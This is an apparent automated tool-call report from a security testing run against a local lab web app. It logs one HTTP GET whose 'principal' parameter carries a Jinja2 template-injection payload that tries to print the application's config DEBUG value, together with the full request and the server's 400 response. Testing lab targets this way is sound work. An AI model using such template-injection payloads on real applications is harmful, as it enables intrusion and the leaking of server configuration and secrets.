# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-17
- **Identifier**: with_block_availability_test
- **Call ID**: 3JDW9xJ5eBW13MRozijgGLQ6jmk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%with x=config%}{%print('%(DEBUG)s' % x ~ '')%}{%endwith%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (399 bytes):
GET /total_loan_payments?principal=%7B%25with+x%3Dconfig%25%7D%7B%25print%28%27%25%28DEBUG%29s%27+%25+x+~+%27%27%29%25%7D%7B%25endwith%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 338ns, connect: 219.057µs, server: 5.319433ms, total: 6.087745ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-1427317516.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 06:52:51 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Type: text/html; charset=utf-8
  10 | Content-Length: 48
  11 | 
  12 > Computed `loan_principal` value is not a number.
                  ^~~~~~~~~~~~~~~                      

``````````

## STDERR

(empty)
